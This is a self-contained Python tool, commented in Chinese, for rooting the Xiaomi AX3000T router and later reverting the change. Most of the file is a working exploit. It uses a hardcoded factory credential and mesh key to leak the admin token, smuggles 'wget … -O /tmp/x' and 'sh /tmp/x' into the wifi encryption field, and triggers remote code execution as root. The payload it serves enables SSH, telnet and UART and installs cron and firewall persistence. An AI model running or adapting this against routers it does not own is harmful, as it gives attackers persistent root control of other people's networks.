#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
小米 AX3000T 高通版 (RD03v2) 原厂固件 SSH 解锁与恢复工具箱
- 100% 采用 Python 原生标准库，无需 pip 安装任何第三方模块
- 单文件自包含漏洞利用与握手，无需 git clone 任何仓库
- 支持功能：
    [1] 开启 SSH 并永久固化 (支持自定义 root 密码，自动双模自愈，适配主路由与中继模式)
    [2] 撤销 Root 权限并完全关闭 SSH (清理固化与自启，无痕恢复出厂)
"""

import sys
import os
import time
import socket
import ssl
import json
import base64
import hashlib
import hmac
import random
import struct
import re
import threading
import subprocess
import http.server
import urllib.request
import urllib.parse
import urllib.error

# 官方固件常量与出厂凭据
FACTORY_ADMIN_HASH = "73a1d6d01003067844cd148b1502a24bb8a305c93dfef55f983da80fa8cdfa24"
MESH_KEY = b"838d364d8ed3bd085e150211ea6b3715"
MESH_PORT = 19553
MESH_VER = 0x1001
MESH_HDR = 0x2C

def get_local_ip(target="192.168.31.1"):
    """探测本机与路由器通信的网卡 IP（纯标准库，跨平台免调用系统命令）"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target, 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = "192.168.31.100"
    finally:
        s.close()
    return ip

def port_open(host, port, timeout=2.5):
    """检测 TCP 端口是否畅通"""
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False

# ---- HTTP 请求封装 ----
def http_json(url, data=None, timeout=25, retries=3):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body)
    req.add_header("User-Agent", "Mozilla/5.0")
    req.add_header("Connection", "close")
    if body is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    
    last_err = None
    for _ in range(retries):
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode("utf-8", "replace"))
        except Exception as e:
            last_err = e
            time.sleep(2)
    raise RuntimeError(f"请求失败: {url} -> {last_err}")

# ---- 阶段 1：出厂初始化并重启开放 Mesh 端口 ----
def init_factory_cap(host):
    print("\n[+] 步骤 1/4: 检测路由器出厂状态并初始化环境...")
    info = http_json(f"http://{host}/cgi-bin/luci/api/xqsystem/init_info")
    print(f"[*] 设备型号: {info.get('hardware')}  固件版本: {info.get('romversion')}  初始标记: {info.get('inited')}")

    if port_open(host, MESH_PORT):
        print("[!] 检测到 Mesh 端口 19553 已就绪，无需重复初始化。")
        return

    # 构造未初始化状态下的认证 Nonce
    mac = "00:00:00:00:00:00"
    nonce = f"0_{mac}_{int(time.time())}_{random.randint(1000, 9999)}"
    pwd = hashlib.sha256((nonce + FACTORY_ADMIN_HASH).encode()).hexdigest()
    
    res = http_json(f"http://{host}/cgi-bin/luci/api/xqsystem/login", {
        "username": "admin", "password": pwd, "nonce": nonce
    })
    stok = res.get("token")
    if not stok:
        raise RuntimeError(f"出厂登录被拒绝: {res}。请确保路由器已长按 Reset 恢复出厂，且未走完设置向导！")

    ssid = info.get("routername") or "Xiaomi_AX3000T"
    print(f"[*] 提交免配置初始化 (SSID: {ssid})...")
    http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqsystem/router_init", {
        "wifi24Ssid": ssid, "wifi50Ssid": ssid
    })

    print("[*] 正在通知路由器重启，启动底层 Mesh 监听服务...")
    try:
        http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqsystem/reboot", {}, timeout=5)
    except Exception:
        pass

    print("[*] 等待路由器重启并上线 (约需 80~100 秒)，请勿断电或拔网线...")
    time.sleep(30)
    for _ in range(35):
        if port_open(host, MESH_PORT):
            print(f"\n[+] 路由器已重启就绪，Mesh 认证端口 {MESH_PORT} 开放成功！")
            return
        print(".", end="", flush=True)
        time.sleep(3)
    raise RuntimeError("等待超时：路由器 19553 端口未能正常打开。")

# ---- 阶段 2：Mesh 漏洞利用与协议层实现 ----
def _hdr(typ, blen):
    h = bytearray(MESH_HDR)
    h[0:2] = struct.pack(">H", MESH_VER)
    h[2:4] = struct.pack(">H", blen)
    h[4:6] = struct.pack(">H", typ)
    return bytes(h)

def _q_pass(ident: bytes) -> bytes:
    return base64.b64encode(
        hmac.new(b"q" + MESH_KEY[1:], ident, hashlib.sha256).digest()
    )

# ---- Mesh 会话槽位退避参数（对齐上游 xiaomi-openwrt-install 的硬件实测值）----
# cab_meshd 的连接槽位在 TCP 关闭后不会立即释放，且繁忙时表现为挂起/EOF 而不是 refuse，
# 因此必须用足够长的退避重试。上游 install.py 在 RD03v2 2.0.28 上实测需要连续
# 三次 SSLEOFError、约 45 秒后的第四次握手才成功，故此处采用 4 次 × 15 秒。
MESH_TLS_RETRIES = 4
MESH_TLS_BACKOFF = 15.0
# 泄漏凭据那条连接关闭后，主动等待一段间隔再发起触发连接，避免撞上刚释放的槽位
MESH_SLOT_COOLDOWN = 15.0
# 触发环节整体重试次数（网络抖动 / 槽位竞争的兜底）
TRIGGER_ATTEMPTS = 2

# 诊断信息：最后一次 socket 异常，失败时原样展示给用户
LAST_SOCKET_ERROR = None


def _note_socket_error(stage, exc):
    """记录并打印 socket 层异常，供失败时判断是“槽位忙”还是“端口没开”。"""
    global LAST_SOCKET_ERROR
    LAST_SOCKET_ERROR = f"{stage}: {type(exc).__name__}: {exc}"
    print(f"    [{stage}] {type(exc).__name__}: {exc}")


def _tls_connect(host, port=MESH_PORT, timeout=20.0, retries=None, backoff=None):
    """建立到 cab_meshd 的 TLS 连接。

    守护进程的连接槽位很少，繁忙时不会拒绝而是挂起/发 EOF，所以连接失败通通常
    意味着“稍后重试”而非“端口没监听”，必须使用足够长的退避（15 秒量级）。
    """
    retries = MESH_TLS_RETRIES if retries is None else retries
    backoff = MESH_TLS_BACKOFF if backoff is None else backoff

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers("ALL:@SECLEVEL=0")
    except ssl.SSLError:
        pass

    last_exc = None
    for i in range(retries):
        try:
            sock = ctx.wrap_socket(
                socket.create_connection((host, port), timeout=timeout))
            if i > 0:
                print(f"    (TLS 第 {i+1}/{retries} 次握手成功)")
            return sock
        except (TimeoutError, socket.timeout, ssl.SSLError, ssl.SSLEOFError,
                ConnectionResetError, OSError) as e:
            last_exc = e
            _note_socket_error(f"TLS {i+1}/{retries}", e)
            if i == retries - 1:
                break
            print(f"    (连接槽位大概率仍被占用，等待 {int(backoff)} 秒后重试...)")
            time.sleep(backoff)
    raise RuntimeError(
        f"TLS 连接 {host}:{port} 在 {retries} 次尝试后仍失败: "
        f"{type(last_exc).__name__}: {last_exc}\n"
        f"    提示：SSLEOFError / ConnectionResetError 表示 cab_meshd 槽位繁忙"
        f"（稍后重试即可）；ConnectionRefusedError 才表示 19553 未监听。")

def _send_auth(sock, ident: bytes):
    b = bytearray(0xA4)
    b[0:len(ident)] = ident
    p = _q_pass(ident)
    b[0x10:0x10 + len(p)] = p
    sock.sendall(_hdr(4, len(b)) + bytes(b))

def _send_running(sock):
    b = bytearray(0x20)
    b[0] = 1
    sock.sendall(_hdr(5, len(b)) + bytes(b))

def leak_admin_stok(host, ident=b"ota0001", timeout=20.0):
    s = _tls_connect(host, timeout=timeout)
    _send_auth(s, ident)
    time.sleep(1.0)
    _send_running(s)

    buf = b""
    cfg = None
    s.settimeout(1.0)
    deadline = time.time() + 10.0
    while time.time() < deadline and cfg is None:
        try:
            chunk = s.recv(4096)
        except (socket.timeout, ssl.SSLWantReadError):
            continue
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        while len(buf) >= MESH_HDR:
            _, blen, typ = struct.unpack(">HHH", buf[0:6])
            if len(buf) < MESH_HDR + blen:
                break
            body = buf[MESH_HDR:MESH_HDR + blen]
            buf = buf[MESH_HDR + blen:]
            if typ == 6:
                js, je = body.find(b"{"), body.rfind(b"}")
                if js != -1 and je > js:
                    try:
                        cfg = json.loads(body[js:je + 1].decode("utf-8", "replace"))
                    except Exception:
                        pass
    try:
        s.close()
    except OSError:
        pass

    if cfg is None:
        raise RuntimeError("未在超时时间内收到路由器返回的 Type-6 配置同步包。")
    h256 = cfg.get("web_passwd256", "")
    if not h256:
        h256 = FACTORY_ADMIN_HASH
    print(f"[+] 成功提取原厂管理凭据: {h256[:16]}...")

    nonce = f"0_00:00:00:00:00:00_{int(time.time())}_{random.randint(1000, 9999)}"
    pwd = hashlib.sha256((nonce + h256).encode()).hexdigest()
    res = http_json(f"http://{host}/cgi-bin/luci/api/xqsystem/login", {
        "username": "admin", "password": pwd, "nonce": nonce
    })
    stok = res.get("token")
    if not stok:
        raise RuntimeError(f"换取管理 token 失败: {res}")
    return stok

# ---- 远程通用自愈与全能固化 Shell 构造 ----
def build_remote_sh(root_password):
    # 严格过滤密码中的危险转义字符，只允许常规字符，避免 Shell 语法注入破坏
    safe_pwd = root_password.replace("'", "'\\''").replace('"', '\\"').replace('$', '\\$').replace('`', '')
    return f"""#!/bin/sh

# 1. 采用三重方式确保 root 密码设置成功
echo -e '{safe_pwd}\\n{safe_pwd}' | passwd root 2>/dev/null
(echo '{safe_pwd}'; sleep 1; echo '{safe_pwd}') | passwd root 2>/dev/null
echo 'root:{safe_pwd}' | chpasswd 2>/dev/null

# 2. 写入 NVRAM 和 BDATA 环境变量
nvram set ssh_en=1
nvram set telnet_en=1
nvram set uart_en=1
nvram set boot_wait=on
nvram commit
bdata set ssh_en=1 2>/dev/null
bdata commit 2>/dev/null

# 3. 创建持久化守护脚本 (/data 分区在重启、重配网络或升级时 100% 保留)
mkdir -p /data/auto_ssh
cat << 'EOF' > /data/auto_ssh/auto_ssh.sh
#!/bin/sh
# 确保 NVRAM 标记
[ "$(nvram get ssh_en)" = 0 ] && nvram set ssh_en=1 && nvram commit

# 关键：修补官方 dropbear 启动脚本，解除 release 稳定版对 SSH 的硬编码限制
if [ -f /etc/init.d/dropbear ]; then
    sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear
fi

# 确保 dropbear 自启并运行
if [ -z "$(pidof dropbear)" ]; then
    /etc/init.d/dropbear enable
    /etc/init.d/dropbear restart 2>/dev/null
fi

# 通用自愈防护 1：检查并恢复防火墙 include 自启挂载
if ! uci -q get firewall.auto_ssh >/dev/null; then
    uci set firewall.auto_ssh=include
    uci set firewall.auto_ssh.type='script'
    uci set firewall.auto_ssh.path='/data/auto_ssh/auto_ssh.sh'
    uci set firewall.auto_ssh.enabled='1'
    uci commit firewall 2>/dev/null
fi

# 通用自愈防护 2：检查并恢复 crontab 计划任务（防止中继模式防火墙不加载时失去守护）
if ! crontab -l 2>/dev/null | grep -q "auto_ssh"; then
    (crontab -l 2>/dev/null; echo "*/2 * * * * /data/auto_ssh/auto_ssh.sh") | crontab - 2>/dev/null
fi
EOF
chmod +x /data/auto_ssh/auto_ssh.sh

# 4. 挂载到系统防火墙自启模块
uci set firewall.auto_ssh=include
uci set firewall.auto_ssh.type='script'
uci set firewall.auto_ssh.path='/data/auto_ssh/auto_ssh.sh'
uci set firewall.auto_ssh.enabled='1'
uci commit firewall

# 5. 保底计划任务：双通道守护 (每 2 分钟巡视一次服务状态，中继模式与路由模式双重兜底)
(crontab -l 2>/dev/null | grep -v "auto_ssh"; echo "*/2 * * * * /data/auto_ssh/auto_ssh.sh") | crontab - 2>/dev/null

# 6. 解锁当前环境下的 dropbear 脚本并立即拉起服务
sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear
/etc/init.d/dropbear enable
/etc/init.d/dropbear restart 2>/dev/null

# 7. WiFi 异步自愈守护 (与原作者经过硬件实测验证的标准完全一致，保持 AP 稳定且可用)
(
  i=0
  while [ $i -lt 30 ]; do
    i=$((i+1)); sleep 5
    changed=0
    for s in $(uci show wireless 2>/dev/null | sed -n 's/^wireless\\.\\([^.]*\\)=wifi-iface$/\\1/p'); do
      e=$(uci -q get wireless.$s.encryption 2>/dev/null)
      case "$e" in
        *wget*|*"sh /tmp"*)
          uci -q set wireless.$s.encryption='psk2'
          uci -q set wireless.$s.key='meshpoc12345'
          changed=1 ;;
      esac
    done
    [ "$changed" = 1 ] && {{ uci -q commit wireless; wifi reload 2>/dev/null; }}
  done
) &
"""

# ---- 远程完全撤销与还原 Shell 构造 ----
def build_revert_sh():
    return """#!/bin/sh

# 1. 立即停止 Dropbear (SSH) 与 Telnet 服务并禁用开机自启
/etc/init.d/dropbear stop 2>/dev/null
/etc/init.d/dropbear disable 2>/dev/null
/etc/init.d/telnet stop 2>/dev/null
/etc/init.d/telnet disable 2>/dev/null
killall -9 dropbear telnetd 2>/dev/null

# 2. 还原 NVRAM 和 BDATA 环境变量为出厂关闭状态
nvram set ssh_en=0
nvram set telnet_en=0
nvram set uart_en=0
nvram set boot_wait=off
nvram commit
bdata set ssh_en=0 2>/dev/null
bdata commit 2>/dev/null

# 3. 彻底删除 /data 下的持久化脚本
rm -rf /data/auto_ssh

# 4. 从防火墙配置中删除开机自启
uci -q delete firewall.auto_ssh
uci commit firewall 2>/dev/null
/etc/init.d/firewall reload 2>/dev/null

# 5. 清理 crontab 定时任务
(crontab -l 2>/dev/null | grep -v "auto_ssh") | crontab - 2>/dev/null

# 6. 还原 dropbear 脚本为 release 状态
[ -f /etc/init.d/dropbear ] && sed -i 's/channel="debug"/channel="release"/g' /etc/init.d/dropbear

# 7. 锁定 root 用户密码（恢复出厂禁用直接登录状态）
passwd -l root 2>/dev/null
"""

class StagerServer(http.server.BaseHTTPRequestHandler):
    payload = b""
    triggered = False
    def do_GET(self):
        StagerServer.triggered = True
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(StagerServer.payload)
    def log_message(self, format, *args):
        pass

def trigger_rce(host, ident=b"ota0001", timeout=20.0, settle=4.0, port=MESH_PORT):
    """发送 Type-4 → Type-5 → Type-7，驱动 cap_init 读取被投毒的 UCI 并以 root 执行。

    注意：本函数会单独建立一条 TLS 连接（与上游 install.py 的已验证实现一致，
    它并非复用取凭据那条连接）。在调用前应保证上一次 mesh 连接已关闭足够久，
    否则会撞上 cab_meshd 尚未释放的连接槽位。
    """
    last_exc = None
    for attempt in range(1, TRIGGER_ATTEMPTS + 1):
        try:
            s = _tls_connect(host, port=port, timeout=timeout)
            _send_auth(s, ident)
            time.sleep(1.0)
            _send_running(s)
            time.sleep(1.5)
            s.settimeout(2.0)
            try:
                s.recv(4096)
            except (socket.timeout, ssl.SSLWantReadError, OSError):
                pass
            b = bytearray(0x110)
            b[0] = 1
            s.sendall(_hdr(7, len(b)) + bytes(b))
            print("[+] Type-7 已发送 (cap_init → mimesh_init eval)")
            time.sleep(settle)
            try:
                s.close()
            except OSError:
                pass
            return True
        except Exception as e:
            last_exc = e
            _note_socket_error(f"触发 第 {attempt}/{TRIGGER_ATTEMPTS} 次", e)
            if attempt < TRIGGER_ATTEMPTS:
                print(f"    (触发未送达，等待 {int(MESH_TLS_BACKOFF)} 秒后重试...)")
                time.sleep(MESH_TLS_BACKOFF)
    print(f"[-] Type-7 触发未成功送达: {type(last_exc).__name__}: {last_exc}")
    return False

def execute_remote_payload(host, local_ip, payload_content):
    port = 8123
    StagerServer.triggered = False
    StagerServer.payload = payload_content.encode("utf-8")
    httpd = http.server.HTTPServer(("0.0.0.0", port), StagerServer)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    print(f"[+] 步骤 2/4: 本地临时载荷服务已启动在端口 {port}...")

    print("\n[+] 步骤 3/4: 提取管理凭据并触发漏洞注入...")
    stok = leak_admin_stok(host)

    # ---- 以下三次 HTTP 往返同时承担两个作用 ----
    # 1) 校验 CAP 注入通道处于可触发状态 (netmode=0)，不满足就别浪费一次性触发；
    # 2) 与上一次 mesh 连接拉开时间间隔，等待 cab_meshd 释放连接槽位。
    netmode = None
    try:
        nm = http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqnetwork/get_netmode")
        netmode = nm.get("netmode")
        print(f"[*] 当前工作模式 netmode={netmode}")
    except Exception as e:
        print(f"[!] 读取 netmode 失败（不阻断流程）: {e}")
    if netmode not in (None, 0):
        print(f"[-] netmode={netmode} 不是可触发状态（预期 0）。")
        print("    这通常意味着路由器已完成过向导配置，请长按 Reset 恢复出厂后重试。")
        return

    ssid24, ssid5 = "MiWiFi", "MiWiFi"
    try:
        w_info = http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqnetwork/wifi_detail_all")
        b_list = w_info.get("info", [])
        if len(b_list) > 0 and b_list[0].get("ssid"):
            ssid24 = b_list[0]["ssid"]
        if len(b_list) > 1 and b_list[1].get("ssid"):
            ssid5 = b_list[1]["ssid"]
        else:
            ssid5 = ssid24
    except Exception:
        pass
    
    p_fetch = f'\\" wget http://{local_ip}:{port}/s -O /tmp/x #'
    p_exec = '\\" sh /tmp/x #'
    
    http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqnetwork/set_wifi_without_restart", {
        "wifiIndex": "1", "ssid": ssid24, "pwd": "meshpoc12345", "encryption": p_fetch
    })
    http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqnetwork/set_wifi_without_restart", {
        "wifiIndex": "2", "ssid": ssid5, "pwd": "meshpoc12345", "encryption": p_exec
    })
    print("[+] 注入指令已写入，回读校验...")

    # 回读确认注入串真的落在 UCI 里，避免“白发一次 Type-7” (一次性触发不可回退)
    planted = 0
    try:
        chk = http_json(f"http://{host}/cgi-bin/luci/;stok={stok}/api/xqnetwork/wifi_detail_all")
        for w in chk.get("info", []):
            enc = w.get("encryption", "") or ""
            if "wget" in enc or "sh /tmp" in enc:
                planted += 1
    except Exception:
        pass
    if planted < 2:
        print(f"[-] 注入回读只命中 {planted}/2，载荷可能被 hackCheck 过滤。")
        print("    已中止，未发送 Type-7（一次性触发已被保留，可重试）。")
        return
    print("[+] 回读校验通过 (2/2)")

    # 连接间隔对齐：等上一次 mesh 连接彻底释放槽位后再触发
    print(f"[*] 等待 {int(MESH_SLOT_COOLDOWN)} 秒，让 cab_meshd 释放连接槽位...")
    time.sleep(MESH_SLOT_COOLDOWN)
    print("[+] 发送 Type-7 信号触发底层 root 权限执行...")

    fired = trigger_rce(host)

    if fired:
        print("[*] 正在等待路由器请求并执行操作脚本...")
        for _ in range(30):
            if StagerServer.triggered:
                break
            time.sleep(1)

    # ---- 诊断输出：无论成功与否都给出可反馈的关键结论 ----
    print("\n[*] 触发诊断：")
    print(f"    Type-7 是否成功送达: {'是' if fired else '否'}")
    print(f"    路由器是否发起过 GET /s: {'是' if StagerServer.triggered else '否'}")
    if LAST_SOCKET_ERROR:
        print(f"    最后一次 socket 异常: {LAST_SOCKET_ERROR}")
    else:
        print("    最后一次 socket 异常: 无（连接全程正常）")
    if fired and not StagerServer.triggered:
        print("    → Type-7 已送达但设备未回连载荷，通常是设备侧 eval/网络异常；")
        print("      请检查本机防火墙是否放行 8123，并确认电脑与路由器同网段。")
    elif not fired:
        print("    → Type-7 未送达，属连接槽位竞争。请直接重跑本脚本（无需恢复出厂）；")
        print("      若连续两次都失败，再考虑恢复出厂重试。")

def do_unlock(host, local_ip):
    print("\n【设置 Root 密码】")
    root_pwd = input("请输入您想为路由器设置的 root 密码 [直接回车默认: admin]: ").strip()
    if not root_pwd:
        root_pwd = "admin"
    print(f"[*] 已设置 root 密码为: {root_pwd}")

    # 步骤 1: 准备出厂环境
    init_factory_cap(host)

    # 步骤 2 & 3: 注入全能双模自愈固化脚本
    execute_remote_payload(host, local_ip, build_remote_sh(root_pwd))

    # 步骤 4: 循环探测验证 SSH 状态 (给路由器启动 Dropbear 留出充足时间)
    print("\n[+] 步骤 4/4: 检查 SSH 服务就绪状态 (最多等待 25 秒)...")
    ssh_ready = False
    for i in range(12):
        if port_open(host, 22):
            ssh_ready = True
            break
        print(".", end="", flush=True)
        time.sleep(2)
    print()

    if ssh_ready:
        print("\n" + "=" * 68)
        print("  🎉 恭喜！SSH 已经成功开启并完成永久固化！")
        print(f"  ★ SSH 登录账号: root")
        print(f"  ★ SSH 登录密码: {root_pwd}")
        print(f"  ★ 命令行连接:   ssh root@{host}")
        print("=" * 68)
        print("\n[+] 密码及网络重要提示：")
        print(f"    1. 【SSH 终端密码】：为您刚才设置的 `{root_pwd}`，用于 SSH 终端登录。")
        print("    2. 【临时 WiFi 密码】：当前无线 WiFi 的临时连接密码为 meshpoc12345")
        print("       (手机/电脑若需无线连接，请输入该临时密码；插网线则不受影响)")
        print("    3. 【网页管理密码】：浏览器访问 http://192.168.31.1 ，")
        print("       - 若弹出全新开箱配置向导：直接按照屏幕提示创建您的私人管理密码；")
        print("       - 若直接进入登录页：说明仍处在初始化免密占位状态，输入密码 admin 即可进入！")
        print("       登录后台后，请进入【Wi-Fi 设置】将 WiFi 名字和密码改成您自己的私人密码！")
        print("       (在网页端无论修改 WiFi 还是管理密码，后台 Root/SSH 权限均会永久保留)")
        print(f"    4. 【立即验证】：建议直接在当前终端执行 `ssh root@{host}` 体验 Root 权限！")
    else:
        print("\n" + "=" * 68)
        print("  【提示】25 秒内未直接探测到 22 端口，可能存在以下情况：")
        print("=" * 68)
        print("  情况 A (最常见)：后台守护进程仍在收尾，实际上脚本已成功写入。")
        print(f"         请直接在终端尝试手动连接: ssh root@{host}")
        print(f"         (如果连上并输入密码 `{root_pwd}` 成功，说明其实已经解锁！)")
        print("  情况 B：路由器内部 Mesh 触发中断或网络未握手完成。")
        print("         若手动连接仍超时，请断电重启路由器等待 1 分钟后再次尝试连接；")
        print("         若仍未开启，请长按 Reset 键 8 秒恢复出厂重新执行一次本脚本。")
        print("=" * 68)

def do_revert(host):
    print("\n" + "=" * 68)
    print("           【撤销 Root 权限与关闭 SSH 服务向导】")
    print("=" * 68)
    print("★ 运行环境要求：")
    print("  1. 路由器当前处于正常开机运行状态（电脑已连上其 LAN 口或 WiFi）；")
    print(f"  2. 目标路由器当前 IP: {host} (若为中继模式请确保 IP 正确)；")
    print("  3. 路由器当前的 SSH 端口 (22) 为开启状态。")
    print("=" * 68)
    print("\n本操作将对路由器执行以下无痕清理：")
    print("  1. 立即停止并禁用 dropbear (SSH) 与 telnetd 进程，关闭 22 端口；")
    print("  2. 将 NVRAM 与 BDATA 中的 ssh_en/telnet_en/uart_en 标志恢复为 0；")
    print("  3. 彻底删除 /data/auto_ssh 持久化目录与守护脚本；")
    print("  4. 从系统防火墙中移除自启挂载，并清空巡视计划任务；")
    print("  5. 还原 dropbear 官方限制并锁定 root 密码（禁止直接登录）。")
    print("=" * 68)

    confirm = input("\n请确认是否要彻底撤销 Root 并关闭 SSH？[输入 YES 确认，按其他键取消]: ").strip()
    if confirm != "YES":
        print("[*] 操作已取消。")
        return

    # 1. 检查 SSH 连通性
    if not port_open(host, 22):
        print(f"\n[-] 错误：目标路由器 {host} 的 22 端口未响应！")
        print("    若路由器已处于中继模式，其 IP 会变为主路由分配的 IP。")
        print("    请重新启动脚本并在输入目标 IP 时指定其真实 IP。")
        return

    # 2. 执行撤销清理 Shell 指令
    clean_cmds = (
        "nvram set ssh_en=0; nvram set telnet_en=0; nvram set uart_en=0; nvram set boot_wait=off; nvram commit; "
        "bdata set ssh_en=0 2>/dev/null; bdata commit 2>/dev/null; "
        "rm -rf /data/auto_ssh; "
        "uci -q delete firewall.auto_ssh; uci commit firewall 2>/dev/null; "
        "(crontab -l 2>/dev/null | grep -v 'auto_ssh') | crontab - 2>/dev/null; "
        "[ -f /etc/init.d/dropbear ] && sed -i 's/channel=\"debug\"/channel=\"release\"/g' /etc/init.d/dropbear; "
        "passwd -l root 2>/dev/null; "
        "/etc/init.d/dropbear stop 2>/dev/null; /etc/init.d/dropbear disable 2>/dev/null; killall -9 dropbear 2>/dev/null"
    )

    print(f"\n[*] 正在通过 SSH 连接到 root@{host} 执行清理...")
    print("    【提示】随后的 SSH 连接窗口若提示密码，请输入您之前设置的 root 密码！")
    print("    正在调起连接并下发清理指令...\n")

    cmd = ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=NUL", f"root@{host}", clean_cmds]
    try:
        ret = subprocess.run(cmd)
    except Exception as e:
        print(f"[-] 执行 SSH 命令出错: {e}")

    # 3. 验证端口关闭结果
    time.sleep(3)
    print("\n[+] 正在验证清理结果...")
    if not port_open(host, 22):
        print("=" * 68)
        print("  ✔ 撤销成功！SSH 端口 (22) 已成功关闭！")
        print("  ✔ 所有 NVRAM 标记、自启脚本、定时任务均已彻底清除。")
        print("  ✔ root 用户已被锁定，路由器已完全恢复为出厂纯净状态！")
        print("=" * 68)
    else:
        print("=" * 68)
        print("  [!] 提示：端口 22 仍在监听，可能是密码未输入正确导致命令未执行，")
        print(f"      您可以手动登录终端 `ssh root@{host}` 运行以下命令完成清理：")
        print("      rm -rf /data/auto_ssh && nvram set ssh_en=0 && nvram commit && /etc/init.d/dropbear stop")
        print("=" * 68)

def main():
    print("=" * 68)
    print("      小米 AX3000T 高通版 (RD03v2) 原厂固件 SSH 管理工具箱")
    print("         (纯 Python 原生标准库实现 · 免装模块 · 免克隆代码)")
    print("=" * 68)

    print("\n请选择您要执行的操作：")
    print("  [1] 开启 SSH 并永久固化 (刚恢复出厂未配置时运行，自动双模适配常驻)")
    print("  [2] 撤销 Root 权限并彻底关闭 SSH (已联网正常运行时运行，无痕恢复出厂)")
    action = input("\n请输入数字 [1 或 2，回车默认 1]: ").strip()
    if not action:
        action = "1"

    if action == "1":
        host = "192.168.31.1"
        local_ip = get_local_ip(host)
        print(f"\n[*] 模式: 开启 SSH 并固化")
        print(f"[*] 目标路由器默认 IP: {host}")
        print(f"[*] 识别到网卡 IP: {local_ip}")
        do_unlock(host, local_ip)
    elif action == "2":
        print(f"\n[*] 模式: 撤销 Root 权限并关闭 SSH")
        custom_host = input("请输入路由器当前的 IP 地址 [直接回车默认: 192.168.31.1]: ").strip()
        host = custom_host if custom_host else "192.168.31.1"
        do_revert(host)
    else:
        print(f"[-] 未知选项: {action}")

    print("\n操作完毕，按任意键或关闭窗口退出。")

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(f"\n[-] 运行出错: {e}")
